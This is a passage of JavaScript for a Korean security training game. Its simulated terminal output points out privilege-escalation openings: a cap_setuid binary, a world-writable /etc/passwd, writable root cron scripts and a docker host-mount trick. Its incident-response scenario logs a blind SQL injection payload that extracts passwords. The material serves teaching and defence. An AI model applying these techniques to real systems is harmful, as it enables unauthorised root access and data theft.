    lines.push('╔══════════════════╗', '║ SUID / SGID 바이너리║', '╚══════════════════╝');
    allSuid.forEach(f => lines.push('  -rwsr-xr-x ' + f + (custom.has(f) ? mark('표준 패키지가 아닌 커스텀 SUID') : '')));
    lines.push('');
    // Capabilities — 표준 + (cap_abuse면) 진짜 하나
    const capReal = M.def.capData || (fk === 'cap_abuse' ? { binary: '/usr/bin/python3.10', cap: 'cap_setuid' } : null);
    lines.push('╔══════════════════╗', '║ Capabilities       ║', '╚══════════════════╝', '  /usr/bin/ping = cap_net_raw+ep', '  /usr/bin/mtr-packet = cap_net_raw+ep');
    if (capReal) lines.push('  ' + capReal.binary + ' = ' + capReal.cap + '+ep' + mark(capReal.cap + ' 로 UID 0 설정 가능'));
    lines.push('');
    // Cron
    const cronRoot = resolve('/var/spool/cron/crontabs/root');
    lines.push('╔══════════════════╗', '║ Cron 작업          ║', '╚══════════════════╝', '  # /etc/crontab', '  17 *  * * *  root  cd / && run-parts --report /etc/cron.hourly');
    if (cronRoot) { cronRoot.content.split('\n').filter(l => l && !l.startsWith('#')).forEach(l => lines.push('  ' + l)); const cronScripts = [...cronRoot.content.matchAll(/\S+\.sh/g)]; cronScripts.forEach(m => { const sn = resolve(m[0]); if (sn && sn.writable) lines.push('  ' + m[0] + mark(m[0] + ' 쓰기 가능 — root cron이 실행')); else if (sn && sn.own === u) lines.push('  ' + m[0] + mark(m[0] + ' 가 ' + u + ' 소유 — root cron이 실행')); else if (sn) lines.push('  ' + m[0]); }); }
    lines.push('');
    // 쓰기 가능한 민감 파일 (passwd_write / path_hijack 등)
    const pw = resolve('/etc/passwd');
    lines.push('╔══════════════════╗', '║ 쓰기 가능 파일/폴더 ║', '╚══════════════════╝', '  /tmp (sticky)', '  /var/tmp (sticky)', '  /dev/shm');
    if (fk === 'passwd_write' || (pw && pw.writable)) lines.push('  -rw-rw-rw- /etc/passwd' + mark('/etc/passwd 가 world-writable — UID 0 계정 추가 가능'));
    lines.push('');
    // 서비스
    if (resolve('/var/run/docker.sock')) { lines.push('╔══════════════════╗', '║ Docker             ║', '╚══════════════════╝', '  /var/run/docker.sock' + (dk ? mark('docker 그룹이면 -v /:/mnt 로 host 마운트') : '  (소켓 접근 권한 없음)'), ''); }
    if (M.mysqlPw) { lines.push('╔══════════════════╗', '║ 서비스 / 설정       ║', '╚══════════════════╝', '  /usr/sbin/mysqld running as root (pid 256)', '  /etc/mysql/app.cnf (0644, ' + u + ' 읽기 가능)' + mark('설정에 DB root 비밀번호 평문'), ''); }
    out(lines.join('\n'), hard ? 'i' : 'w');
  }
  else out(`${c}: 명령을 찾을 수 없습니다. help 를 보세요.`, 'e');
}
function complete() { // Tab 자동완성: 첫 단어는 명령, 그 뒤는 경로
  const inp = byId('tin'), parts = inp.value.split(/\s+/), last = parts[parts.length - 1]; let opts;
  if (parts.length === 1) opts = CMDS.filter(c => c.startsWith(last));
  else { const i = last.lastIndexOf('/'), dpart = i >= 0 ? last.slice(0, i + 1) : '', pre = last.slice(i + 1); const dn = resolve(abspath(dpart || '.')); if (!dn || dn.t !== 'd') return;
    opts = Object.keys(dn.children).filter(n => n.startsWith(pre) && (pre.startsWith('.') || !n.startsWith('.'))).map(n => dpart + n + (dn.children[n].t === 'd' ? '/' : '')); }
  if (!opts.length) return SFX.err();
  let fill = opts[0];
  if (opts.length > 1) { let k = 0; while (opts[0][k] && opts.every(o => o[k] === opts[0][k])) k++; fill = opts[0].slice(0, k); tprint(opts.map(o => o.replace(/\/$/, '').split('/').pop() + (o.endsWith('/') ? '/' : '')).join('  '), 'g'); }
  else if (parts.length === 1) fill += ' ';
  parts[parts.length - 1] = fill; inp.value = parts.join(' '); SFX.blip();
}
let pwCb = null;
function askPw(label, cb) { M.pwMode = true; pwCb = cb; byId('tprompt').textContent = label; byId('tin').type = 'password'; byId('tin').value = ''; byId('tin').focus(); }
byId('tform').addEventListener('submit', e => {
  e.preventDefault(); if (M && M.paused) return; const v = byId('tin').value; byId('tin').value = '';
  if (M && M.pwMode) { M.pwMode = false; byId('tin').type = 'text'; byId('tout').innerHTML += line('••••••', ''); const cb = pwCb; pwCb = null; setPrompt(); if (cb) cb(v); return; }
  if (M && M.def.side === 'red' && !M.won && !M.lost) { SFX.enter(); runCmd(v); }
});
byId('tin').addEventListener('keydown', e => {
  if (!M || M.def.side !== 'red' || M.pwMode) return; const t = byId('tin');
  if (e.key === 'Tab') { e.preventDefault(); complete(); }
  else if (e.key === 'ArrowUp') { e.preventDefault(); if (M.hi > 0) t.value = M.hist[--M.hi]; }
  else if (e.key === 'ArrowDown') { e.preventDefault(); M.hi = Math.min(M.hist.length, M.hi + 1); t.value = M.hist[M.hi] || ''; }
  else if (e.key === 'l' && e.ctrlKey) { e.preventDefault(); byId('tout').innerHTML = ''; }
});
byId('tin').addEventListener('input', () => SFX.key());
byId('chips').addEventListener('click', e => { const b = e.target.closest('button'); if (!b || !M || M.def.side !== 'red' || M.pwMode || M.paused) return; const c = b.dataset.c; if (c.endsWith(' ')) typeCmd(c); else if (!M.won && !M.lost) { SFX.enter(); runCmd(c); focusTin(); } });
byId('tout').addEventListener('click', () => { if (!String(getSelection()) && !COARSE) byId('tin').focus(); });
// ── 모바일 입력 보조 키바: 데스크톱의 Tab(자동완성)·↑(히스토리)·Enter와 치기 힘든 기호를 탭으로 제공(난이도 정체성 유지 — 정답을 주지 않음) ──
(function setupMobileKeys() {
  const bar = byId('mkeys'); if (!bar) return;
  bar.innerHTML = '<button type="button" data-mk="complete" title="자동완성(Tab)">↹ 자동완성</button>'
    + '<button type="button" data-mk="hist" title="지난 명령(↑)">↑</button>'
    + '<button type="button" data-mk="bksp" title="지우기">⌫</button>'
    + [['␣', ' '], ['/', '/'], ['-', '-'], ['.', '.'], ['~', '~'], ['\'', '\''], [':', ':'], ['*', '*'], ['|', ' | ']].map(p => `<button type="button" data-mk="ins" data-v="${esc(p[1])}">${esc(p[0])}</button>`).join('')
    + '<button type="button" class="mk-run" data-mk="run" title="실행(Enter)">▶ 실행</button>';
  // pointerdown 기본동작 차단: 버튼을 눌러도 입력창 포커스(키보드)가 닫히지 않게 유지
  bar.addEventListener('pointerdown', e => { if (e.target.closest('button')) e.preventDefault(); });
  bar.addEventListener('click', e => {
    const b = e.target.closest('button'); if (!b || !M || M.def.side !== 'red' || M.pwMode || M.paused || M.won || M.lost) return;
    const t = byId('tin'), a = b.dataset.mk;
    if (a === 'complete') { if (typeof complete === 'function') complete(); }
    else if (a === 'hist') { if (M.hist && M.hi > 0) t.value = M.hist[--M.hi]; }
    else if (a === 'bksp') { t.value = t.value.slice(0, -1); SFX.key(); }
    else if (a === 'run') { const v = t.value; t.value = ''; if (v) { SFX.enter(); runCmd(v); } }
    else if (a === 'ins') { t.value += (b.dataset.v || ''); SFX.key(); }
    else return;
    SFX.blip();
  });
  if (COARSE) bar.hidden = false;
})();
// ── 가상 키보드 대응: VisualViewport로 보이는 높이/키보드 인셋을 CSS 변수로 노출해 입력창이 키보드 위로 떠오르게 한다 ──
(function kbPin() {
  const vv = window.visualViewport; if (!vv) return; const root = document.documentElement;
  function upd() {
    root.style.setProperty('--vvh', vv.height + 'px');
    root.style.setProperty('--vvtop', (vv.offsetTop || 0) + 'px');
    const kb = Math.max(0, (window.innerHeight || vv.height) - vv.height - (vv.offsetTop || 0));
    root.style.setProperty('--kb', kb + 'px');
    document.body.classList.toggle('kb-open', kb > 80);
  }
  vv.addEventListener('resize', upd); vv.addEventListener('scroll', upd); upd();
})();
function redStats() { return `⏱ ${fmtTime(elapsedMs())} · ⌨️ 명령 ${M.cmds}개 · 📢 소음 ${M.errs}회 · 💡 힌트 ${M.hintI}회`; }
function winRed() {
  stopTimer(); if (!PVP.on) clearRun(); setDanger(false); const n = goalN(); for (let i = 0; i < n; i++) redGoal(i); M.goal = n; renderGoals(redGoals(), n); setRings(0);
  tprint('🏴 flag 획득! 보석을 손에 넣었어요.', 'g');
  if (PVP.on) { pvpSend({ t: 'pvp', k: 'win', w: 'red' }); finishMission('🏴', 'flag 획득!', '상대 방패보다 먼저 보석을 열었어요!', [], null, false, redStats()); pvpEnd(); return; }
  const drops = [], rnd = M.def.random;
  if (rnd) randomDrops(drops);
  else {
    if (!G.cleared[M.def.id]) { if (unlock(G.items, M.def.drop)) drops.push(dropOf(M.def.drop)); if (!M.usedHint && !M.diff.guide && unlock(G.items, 'lens')) drops.push(dropOf('lens')); if (unlock(G.codex, M.def.codex)) drops.push(codexDrop(M.def.codex)); G.medals++; drops.push({ di: '🎖️', b: '침투 훈장', s: M.def.title }); }
    const tk = gainTokens('m_' + M.def.id, (M.usedHint || M.diff.guide) ? 1 : 2); if (tk) drops.push({ di: '⚡', b: '통찰 토큰 +' + tk, s: '전투 아레나 버프' });
    G.cleared[M.def.id] = 1; checkCrown(drops);
  }
  persist(); SFX.brk(); const me = M;
  const finish = () => { if (M === me) finishMission('🏴', 'flag 획득!', rnd ? (M.def.challenge ? M.def.route : '침투 경로: ' + M.def.route) : '창이 보석을 열었어요.', drops, M.def.teach, false, redStats()); };
  setTimeout(() => { if (M !== me) return; if (M.def.rootTech) askRootCause(me, drops, finish); else finish(); }, 700);
}
function askRootCause(me, drops, finish) { // "왜 root가 됐나?" — 행동을 원리로 연결(ATT&CK)
  const key = M.def.rootTech, opts = techChoices(key, M.def.seed + ':root');
  byId('cxQ').textContent = 'root 권한을 얻은 핵심 원리는? (ATT&CK)';
  byId('cxOpts').innerHTML = opts.map(k => `<button type="button" data-tk="${k}"><b>${esc(techLabel(k))}</b><small>${esc(ATTACK[k].ds)}</small></button>`).join('');
  byId('cxWhy').textContent = ''; byId('cxGo').hidden = true;
  byId('cxOpts').querySelectorAll('button').forEach(b => b.addEventListener('click', () => {
    if (M !== me || M.rcDone) return; M.rcDone = true; const right = b.dataset.tk === key;
    byId('cxOpts').querySelectorAll('button').forEach(x => { x.disabled = true; if (x.dataset.tk === key) x.classList.add('tright'); else if (x === b) x.classList.add('wrong'); });
    if (right) { M.rcRight = true; SFX.ok(); const tk = gainTokens('rc_' + M.def.id + (M.def.seed || ''), 1); if (tk) drops.push({ di: '🧠', b: '통찰 토큰 +1', s: '원리를 정확히 짚음' }); }
    else SFX.err();
    byId('cxWhy').innerHTML = `${right ? '✅ 정확해요!' : '❌ 정답은 ' + esc(techLabel(key))} — ${esc(ATTACK[key].ds)}`;
    byId('cxGo').hidden = false;
  }));
  byId('cxGo').onclick = () => { byId('concept').hidden = true; M.rcDone = false; finish(); };
  byId('concept').hidden = false;
}
function loseRed() {
  M.lost = true; stopTimer(); if (!PVP.on) clearRun(); setDanger(false); tprint('🚨 연결이 끊겼습니다 — 방패가 흔적을 따라왔어요.', 'e');
  if (PVP.on) { pvpEnd(); finishMission('🚨', '발각!', '상대 방패에게 발각됐어요!', [], null, true, redStats()); return; }
  const h0 = M.def.hints && M.def.hints[0]; const loseHint = Array.isArray(h0) && h0[0] ? h0[0].d : (typeof h0 === 'string' ? h0 : null);
  finishMission('🚨', '발각!', '추적도가 가득 찼어요. 더 조용하고 빠르게 다시 도전!', [], loseHint, true, redStats(), '다음엔');
}

/* ───────── 방패(守) : 관제탑 실시간 대응 ───────── */
const HOLD_MS = 600;
function startBlue(m) {
  if (m.mode === 'liveir') return startBlueIR(m);
  M.stageI = 0; M.meter = 0; M.won = false; M.lost = false; M.fp = 0; M.wrong = 0; M.rise = m.rise * M.diff.riseK;
  M.iocs = []; M.corrBonus = false;
  byId('openFiles').hidden = true; byId('openTerm').hidden = true; byId('openSoc').hidden = false; byId('openBurp').hidden = true; byId('openShark').hidden = true; byId('openBrowser').hidden = true; byId('openZap').hidden = true;
  if (m.sol && m.sol.pivot) {
    M.net = buildNet(m); byId('openNet').hidden = false; renderNet(M.net); updateNet();
  } else { M.net = null; byId('openNet').hidden = true; }
  byId('meterLbl').textContent = '침투도'; setMeter(0); setRings(3); ringTint(0x4fb3e8);
  byId('slog').innerHTML = ''; byId('sioc').hidden = true; byId('siocList').innerHTML = '';
  byId('sfilter').querySelectorAll('button').forEach(x => x.classList.remove('on'));
  byId('sfilter').querySelector('[data-src="all"]').classList.add('on');
  openWin('winSoc'); enterStage(0);
  mTimer = setInterval(blueTick, 100);
  if (PVP.on) { pvpUpdateOpp(); toast('🛡️ 대전 시작! 상대 창이 flag를 열기 전에 모든 단계를 방어하세요'); }
  else toast('🗼 수상한 신호를 눌러 표시하고, 맞는 대응을 꾹 눌러 실행하세요');
}
function enterStage(i) {
  const m = M.def, me = M; if (i >= m.stages.length) return; const st = m.stages[i];
  M.stageI = i; M.answered = false; M.arrived = false; M.flagged = 0; M.need = st.sig.filter(s => s.k === 'attack').length;
  M.corrBonus = false;
  renderGoals(m.stages.map(s => s.name), i); updateGuide(); byId('hintBox').hidden = true;
  if (M.net) updateNet();
  byId('sfilter').querySelectorAll('button').forEach(x => x.classList.remove('on'));
  byId('sfilter').querySelector('[data-src="all"]').classList.add('on');
  const log = byId('slog'); log.querySelectorAll('.sline').forEach(el => el.classList.add('old'));
  if (i > 0) { const d = document.createElement('div'); d.className = 'sdiv'; d.textContent = '▼ 새 신호'; log.appendChild(d); }
  byId('sact').innerHTML = '📡 신호 수신 중…';
  const live = () => M === me && M.stageI === i && !M.won && !M.lost;
  st.sig.forEach((s, k) => later(() => { if (live()) pushSignal(s); }, 400 + k * 900));
  later(() => { if (live()) { M.arrived = true; showActions(st); } }, 400 + st.sig.length * 900);
  saveRun();
}
function sevLabel(s) { return ({ info: 'INFO', low: 'LOW', medium: 'MED', high: 'HIGH', critical: 'CRIT' })[s] || 'INFO'; }
function srcLabel(s) { return ({ auth: 'auth.log', access: 'access.log', syslog: 'syslog', suricata: 'Suricata', wazuh: 'Wazuh', edr: 'EDR', siem: 'SIEM', netflow: 'NetFlow' })[s] || s; }
function pushSignal(s) {
  const el = document.createElement('button'); el.type = 'button'; el.className = 'sline'; el.dataset.src = s.src;
  const tsPart = s.ts ? `<span class="ts">${esc(s.ts)}</span>` : '';
  const sevPart = s.sev ? `<span class="sev ${s.sev}">${sevLabel(s.sev)}</span>` : '';
  el.innerHTML = `${tsPart}${sevPart}<span class="tag"></span><span class="src ${s.src}">[${srcLabel(s.src)}]</span>${esc(s.t)}`;
  el.addEventListener('click', () => tagSignal(s, el));
  byId('slog').appendChild(el); byId('slog').scrollTop = byId('slog').scrollHeight; SFX.blip(); alarm = Math.max(alarm, .35);
  applyLogFilter();
}
function tagSignal(s, el) { // 신호 분류: 공격이면 표시, 정상이면 오탐
  if (!M || M.answered || M.won || M.lost || el.dataset.t || el.classList.contains('old')) return;
  if (s.k === 'attack') {
    el.dataset.t = 'a'; el.classList.add('mark'); el.querySelector('.tag').textContent = '🚨 수상';
    M.flagged++; alarm = 1; SFX.alarm();
    byId('openSoc').classList.add('alert'); setTimeout(() => byId('openSoc').classList.remove('alert'), 900);
    if (s.ioc && s.ioc.length) { s.ioc.forEach(i => addIOC(i)); byId('sioc').hidden = false; }
    syncActs(); checkCorrelation();
  } else {
    el.dataset.t = 'n'; el.classList.add('ok'); el.querySelector('.tag').textContent = '정상 · 오탐';
    M.fp++; M.meter = Math.min(100, M.meter + 5); shake = .4; SFX.err();
    toast('⚠️ 오탐! 그건 정상 신호예요 (침투도 +5)', true);
  }
}
function addIOC(ioc) {
  if (!M.iocs) M.iocs = [];
  if (M.iocs.some(i => i.type === ioc.type && i.val === ioc.val)) return;
  M.iocs.push(ioc);
  const tl = { ip: '🌐 IP', user: '👤 사용자', path: '📁 경로', cmd: '⌨️ 명령', port: '🔌 포트', corr: '🔗 상관(소스)' }[ioc.type] || ioc.type;
  const tc = { ip: 'ioc-ip', user: 'ioc-user', path: 'ioc-path', cmd: 'ioc-cmd', port: 'ioc-port', corr: 'ioc-cmd' }[ioc.type] || '';
  const tag = document.createElement('span'); tag.className = 'ioc-tag ' + tc;
  tag.textContent = `${tl}: ${ioc.val}`; byId('siocList').appendChild(tag);
}
function checkCorrelation() {
  if (M.flagged >= M.need && !M.corrBonus) {
    M.corrBonus = true; M.meter = Math.max(0, M.meter - 8);
    toast('🔗 상관분석 완료! 공격 신호를 모두 연결했어요 (침투도 -8)');
  }
}
byId('sfilter').querySelectorAll('button').forEach(b => b.addEventListener('click', () => {
  byId('sfilter').querySelectorAll('button').forEach(x => x.classList.remove('on'));
  b.classList.add('on'); applyLogFilter();
}));
function applyLogFilter() {
  const on = byId('sfilter').querySelector('.on'); if (!on) return;
  const src = on.dataset.src;
  byId('slog').querySelectorAll('.sline').forEach(el => {
    if (src === 'all') el.style.display = '';
    else if (src === 'ids') el.style.display = (el.dataset.src === 'suricata' || el.dataset.src === 'wazuh') ? '' : 'none';
    else el.style.display = el.dataset.src === src ? '' : 'none';
  });
}
function showActions(st) {
  byId('sact').innerHTML = `<div class="q"><b>${esc(st.q)}</b><span class="lockmsg" id="lockMsg"></span></div><div class="acts">` + st.acts.map((a, i) => `<button type="button" data-i="${i}" disabled><i class="hold"></i><span>${esc(a.t)}</span></button>`).join('') + '</div><div class="why" id="why"></div>';
  byId('sact').querySelectorAll('.acts button').forEach(b => bindHold(b, st)); syncActs();
}
function syncActs() { // 수상한 신호를 다 표시해야 대응 버튼이 열린다
  const lm = byId('lockMsg'); if (!lm || !M) return; const ready = M.arrived && M.flagged >= M.need;
  lm.textContent = ready ? '🛡️ 대응을 꾹 눌러 실행' : `🚨 수상한 신호 ${M.need - M.flagged}개를 먼저 눌러 표시`; lm.classList.toggle('ready', ready);
  byId('sact').querySelectorAll('.acts button:not(.wrong)').forEach(b => b.disabled = !ready);
}
function bindHold(b, st) { // 꾹 누르면 게이지가 차고 실행 — 마구 누르기 방지 + 손맛
  let t = null; const cancel = () => { if (t) { clearTimeout(t); t = null; } b.classList.remove('holding'); };
  b.addEventListener('pointerdown', () => { if (b.disabled) return; b.classList.add('holding'); SFX.blip(); t = setTimeout(() => { t = null; b.classList.remove('holding'); chooseAct(st, +b.dataset.i); }, HOLD_MS); });
  ['pointerup', 'pointerleave', 'pointercancel'].forEach(ev => b.addEventListener(ev, cancel));
  b.addEventListener('click', e => { if (e.detail === 0 && !b.disabled) chooseAct(st, +b.dataset.i); }); // 키보드(Enter/Space)는 바로 실행
  b.addEventListener('contextmenu', e => e.preventDefault());
}
function chooseAct(st, i) {
  if (!M || M.answered || M.won || M.lost) return; const a = st.acts[i], me = M;
  if (a.ok) { M.answered = true; M.meter = Math.max(0, M.meter - 18); SFX.ok(); toast('✅ ' + st.pass);
    if (PVP.on && PVP.side === 'blue') pvpSend({ t: 'pvp', k: 'defense', s: M.stageI });
    const advance = () => { if (M !== me || M.lost) return; if (M.stageI + 1 >= M.def.stages.length) winBlue(); else enterStage(M.stageI + 1); };
    if (st.tech && ATTACK[st.tech]) askTech(st, me, advance); else { byId('sact').innerHTML = `<div class="pass">✅ ${esc(st.pass)}</div>`; later(advance, 1100); } }
  else { M.wrong++; M.meter = Math.min(100, M.meter + 16); shake = .8; alarm = 1; SFX.bad();
    const b = byId('sact').querySelector(`.acts button[data-i="${i}"]`); if (b) { b.classList.add('wrong'); b.disabled = true; }
    const w = byId('why'); if (w) w.textContent = '❌ ' + (a.why || '잘못된 대응이에요.'); else toast('❌ ' + (a.why || '잘못된 대응이에요.'), true); }
}
function askTech(st, me, advance) { // 이 단계가 어떤 ATT&CK 기법인지 식별 — 상관분석·프레임워크 학습
  const opts = techChoices(st.tech, M.def.seed + ':' + st.name);
  byId('sact').innerHTML = `<div class="pass">✅ ${esc(st.pass)}</div><div class="q"><b>🧭 이 단계는 어떤 ATT&CK 기법인가요?</b></div><div class="acts tech">` + opts.map(k => `<button type="button" data-tk="${k}"><span>${esc(techLabel(k))}</span></button>`).join('') + '</div><div class="why" id="why"></div>';
  byId('sact').querySelectorAll('.acts button').forEach(b => b.addEventListener('click', () => {
    if (M !== me || M.lost || M.techDone) return; M.techDone = true; const k = b.dataset.tk, right = k === st.tech;
    byId('sact').querySelectorAll('.acts button').forEach(x => { x.disabled = true; if (x.dataset.tk === st.tech) x.classList.add('tright'); else if (x === b) x.classList.add('wrong'); });
    if (right) { M.techRight = (M.techRight || 0) + 1; SFX.ok(); } else { SFX.err(); }
    byId('why').innerHTML = `${right ? '✅ 정확해요' : '❌ 정답은 ' + esc(techLabel(st.tech))} — ${esc(ATTACK[st.tech].ds)}`;
    later(() => { M.techDone = false; advance(); }, right ? 1300 : 2200);
  }));
}
function blueTick() {
  if (!M || M.won || M.lost) return; const r = PVP.on ? M.rise * .03 : M.rise * .1; if (!M.answered) M.meter = Math.min(100, M.meter + r);
  setMeter(M.meter); pressure(M.meter); ringHeat(M.meter / 100);
  if (M.meter >= 100) loseBlue(); else autoSave();
}
function blueStats() { return `⏱ ${fmtTime(elapsedMs())} · 🧭 기법 ${M.techRight || 0}/${M.def.stages.length} · 📌 IOC ${(M.iocs || []).length}개 · 🚨 오탐 ${M.fp}회 · ❌ 오판 ${M.wrong}회 · 💡 힌트 ${M.hintI}회`; }
function winBlue() {
  if (M.won) return; M.won = true; stopTimer(); if (!PVP.on) clearRun(); setDanger(false); ringTint(0x6fd49a); renderGoals(M.def.stages.map(s => s.name), M.def.stages.length);
  if (PVP.on) { pvpSend({ t: 'pvp', k: 'win', w: 'blue' }); finishMission('🛡️', '침입 저지!', '상대 창보다 먼저 모든 단계를 방어했어요!', [], null, false, blueStats()); pvpEnd(); return; }
  const drops = [], rnd = M.def.random;
  if (rnd) randomDrops(drops);
  else {
    if (!G.cleared[M.def.id]) { if (unlock(G.items, M.def.drop)) drops.push(dropOf(M.def.drop)); if (!M.usedHint && !M.diff.guide && unlock(G.items, 'lens')) drops.push(dropOf('lens')); if (unlock(G.codex, M.def.codex)) drops.push(codexDrop(M.def.codex)); G.medals++; drops.push({ di: '🎖️', b: '수호 훈장', s: M.def.title }); }
    const tk = gainTokens('m_' + M.def.id, (M.usedHint || M.diff.guide) ? 1 : 2); if (tk) drops.push({ di: '⚡', b: '통찰 토큰 +' + tk, s: '전투 아레나 버프' });
    G.cleared[M.def.id] = 1; checkCrown(drops);
  }
  persist(); finishMission('🛡️', '침입 저지!', rnd ? '방어 성공! 막은 경로: ' + M.def.route : '단계마다 맞는 방어로 보석을 지켰어요.', drops, M.def.teach, false, blueStats());
}
function loseBlue() {
  M.lost = true; stopTimer(); if (!PVP.on) clearRun(); setDanger(false); setRings(0);
  if (PVP.on) { pvpEnd(); finishMission('🏴', '침투당했어요!', '침투도가 가득 찼어요 — 상대 창이 너무 빨랐어요!', [], null, true, blueStats()); return; }
  finishMission('🏴', '침투 성공…', '창이 보석을 열었어요. 어느 단계에서 늦었는지 복기하고 다시 도전!', [], M.def.teach, true, blueStats());
}

/* ═════════ 방패 라이브 침해대응(Live IR) — 실시간 로그 레이스 + 손으로 하는 봉쇄 ═════════ */
// 1차 수직 슬라이스: SQL Injection 데이터 탈취 사고. 스트리밍 로그를 보며 공격자가
// 탈취(exfil)를 끝내기 전에 WAF 규칙·Vault 자격증명 회수·Secure coding 수정을 손으로 처리.
const rint = (a, b) => a + Math.floor(Math.random() * (b - a + 1));
function IR_NOISE() {
  const r = () => `10.66.1.${10 + Math.floor(Math.random() * 200)}`;
  const pool = [
    { src: 'access', sev: 'info', t: `${r()} - - "GET /api/status HTTP/1.1" 200 42` },
    { src: 'access', sev: 'info', t: `${r()} - - "GET /health HTTP/1.1" 200 2` },
    { src: 'auth', sev: 'info', t: `ubuntu-arena sshd[${1000 + Math.floor(Math.random() * 9000)}]: Accepted publickey for deploy from 10.66.1.5` },
    { src: 'syslog', sev: 'info', t: `ubuntu-arena CRON[${1000 + Math.floor(Math.random() * 9000)}]: (root) CMD (/opt/app/backup.sh)` },
    { src: 'access', sev: 'info', t: `${r()} - - "POST /api/logs HTTP/1.1" 201 44` },
  ];
  const n = pool[Math.floor(Math.random() * pool.length)]; n.k = 'normal'; return n;
}
// 사고 유형 레지스트리: 각 사고가 로그 생성·봉쇄 콘솔·승리조건을 정의하고 공통 런타임이 구동한다.
const IR_INCIDENTS = {
  sqli: {
    title: '라이브 침해대응: SQL Injection 데이터 탈취', meterBase: '탈취 진행도', codex: 'blindsqli',
    route: 'WAF 차단 → Vault 자격증명 회수 → Secure coding 패치',
    containKeys: ['waf', 'vault', 'code'], triageNeeds: ['ip', 'endpoint', 'tech'],
    rootKeys: ['code'], adaptLines: ['WAF 우회 시도 — 인라인 주석/URL 인코딩으로 페이로드 난독화', '차단 우회 — 분할 쿼리(stacked)로 재시도', '느려졌지만 추출 계속 — prepared statement 미적용'],
    consoles: [
      { key: 'waf', icon: '🛡️', title: 'WAF 규칙', goal: 'WAF 즉시 차단', sub: 'Cloudflare/ModSecurity — 즉시 요청 차단(시간 벌기)' },
      { key: 'vault', icon: '🔐', title: 'Vault 자격증명', goal: '자격증명 회수(Vault)', sub: '노출된 DB 자격증명 회수·로테이션' },
      { key: 'code', icon: '🧩', title: 'Secure coding', goal: '코드 패치(Secure coding)', sub: '취약 쿼리를 Prepared Statement로 패치(근본 원인)' },
    ],
    rateByDiff: { easy: 1.7, normal: 3.0, hard: 4.8 },
    build(seed, rng, core) {
      const dbName = core.org.replace(/\s/g, '_').toLowerCase() + '_db';
      return { atkIp: '10.66.0.' + (9 + Math.floor(rng() * 40)), dbName, endpoint: '/gallery.php', param: 'id', table: 'users',
        secret: { path: 'database/creds/app-db', user: 'app_rw' }, decoySecrets: ['kv/analytics-api', 'kv/smtp-relay'] };
    },
    brief(core, inc) { return `${core.org} 웹서버에서 실시간 침입 경보가 발생했습니다. 공격자(${inc.atkIp})가 gallery.php?id= 에 Blind SQL Injection을 퍼부어 users 테이블의 자격증명을 추출 중이며, 곧 외부로 반출(exfil)하려 합니다.\n\nSOC 분석가로서 ① 스트리밍 로그에서 공격을 식별(triage)하고 ② 공격자가 탈취를 완료하기 전에 WAF 차단·Vault 자격증명 회수·취약 코드 수정을 손으로 처리해 침해를 봉쇄하세요. 탈취 진행도가 100%에 도달하면 패배합니다.`; },
    teach: 'SQLi 침해 실시간 대응: (1) 식별 — 로그에서 공격 출발지·대상 엔드포인트·기법을 특정한다. (2) 봉쇄 — WAF로 즉시 요청을 차단(시간 벌기), Vault로 노출 자격증명을 회수·로테이션해 피해를 무력화, 그리고 근본 원인인 취약 쿼리를 Prepared Statement로 패치한다. 즉시 차단(WAF)→피해 무력화(Vault)→근본 패치(코드) 순서가 실무 containment의 핵심이다.',
    phaseLabel: x => x >= 90 ? '🔴 데이터 반출(EXFIL)' : x >= 55 ? '🟠 자격증명 추출' : x >= 25 ? '🟡 주입·덤프 진행' : '🟢 정찰',
    rateFactor(ct) { let f = 1; if (ct.code) f *= 0.10; else if (ct.waf) f *= 0.38; if (ct.vault) f *= 0.85; return f; },
    initialAlert(inc) { return { src: 'wazuh', sev: 'critical', k: 'attack', ioc: [{ type: 'ip', val: inc.atkIp }, { type: 'path', val: inc.endpoint }, { type: 'cmd', val: 'blind-sqli' }], t: `rule 942100 · [CRITICAL] SQL Injection 공격 탐지 — ${inc.atkIp} → ${inc.endpoint}?${inc.param}=` }; },
    triageFromIoc(i) { return i.type === 'ip' ? 'ip' : i.type === 'path' ? 'endpoint' : (i.type === 'cmd' && /sqli/i.test(i.val)) ? 'tech' : null; },
    triageToast(inc) { return '🔗 식별 완료 — 출발지 ' + inc.atkIp + ' · ' + inc.endpoint + ' · Blind SQLi. 이제 봉쇄하세요'; },
    nextLine(ir) {
      const inc = ir.inc, atk = inc.atkIp;
      if (ir.contain.code && Math.random() < 0.6) return { src: 'access', sev: 'info', k: 'normal', t: `${atk} - - "GET ${inc.endpoint}?${inc.param}=1' AND... " 400 ${rint(20, 49)} — 쿼리 파라미터화됨, 주입 무효` };
      if (ir.contain.waf && Math.random() < 0.6) return { src: 'wazuh', sev: 'low', k: 'normal', t: `rule 942100 · ModSecurity BLOCK ${atk} → ${inc.endpoint}?${inc.param}= (403) — 차단됨` };
      if (Math.random() < 0.34) return IR_NOISE();
      const ph = ir.phase;
      if (ph <= 1) return { src: 'suricata', sev: 'high', k: 'attack', ioc: [{ type: 'ip', val: atk }, { type: 'path', val: inc.endpoint }], t: `[**] ET WEB_SERVER SQL Injection probe [**] {TCP} ${atk} → ${inc.endpoint}?${inc.param}=1'` };
      if (ph === 2) return { src: 'access', sev: 'high', k: 'attack', ioc: [{ type: 'cmd', val: 'blind-sqli' }, { type: 'path', val: inc.endpoint }], t: `${atk} - - "GET ${inc.endpoint}?${inc.param}=1'%20AND%20ASCII(SUBSTRING((SELECT%20password%20FROM%20${inc.table}),${rint(1, 8)},1))>${rint(64, 93)}-- HTTP/1.1" 200` };
      if (ph === 3) return { src: 'wazuh', sev: 'critical', k: 'attack', ioc: [{ type: 'ip', val: atk }, { type: 'cmd', val: 'blind-sqli' }], t: `rule 100501 · ${inc.dbName}.${inc.table} 자격증명 추출 진행 — ${atk} retrieved: ${['a', 'ad', 'adm', 'admi', 'admin'][rint(0, 4)]}***` };
      return { src: 'suricata', sev: 'critical', k: 'attack', ioc: [{ type: 'ip', val: atk }], t: `[**] ET EXFIL large outbound transfer [**] {TCP} ${M.hostname || 'ubuntu-arena'} → ${atk} — ${rint(100, 499)}KB (users dump)` };
    },
    winMsg(ir) { return `탈취 ${Math.round(ir.exfil)}%에서 막았어요 — WAF 차단·자격증명 회수·코드 패치로 공격자를 완전히 차단했습니다.`; },
    loseMsg: '공격자가 고객 데이터를 먼저 반출했어요 — 어디서 늦었는지(즉시 WAF 차단으로 시간 벌기 → Vault 회수 → 코드 패치) 복기하고 다시 도전!',
  },
  cookie: {
    title: '라이브 침해대응: 탈취된 세션 쿠키', meterBase: '계정 장악 진행도', codex: 'cookiesteal',
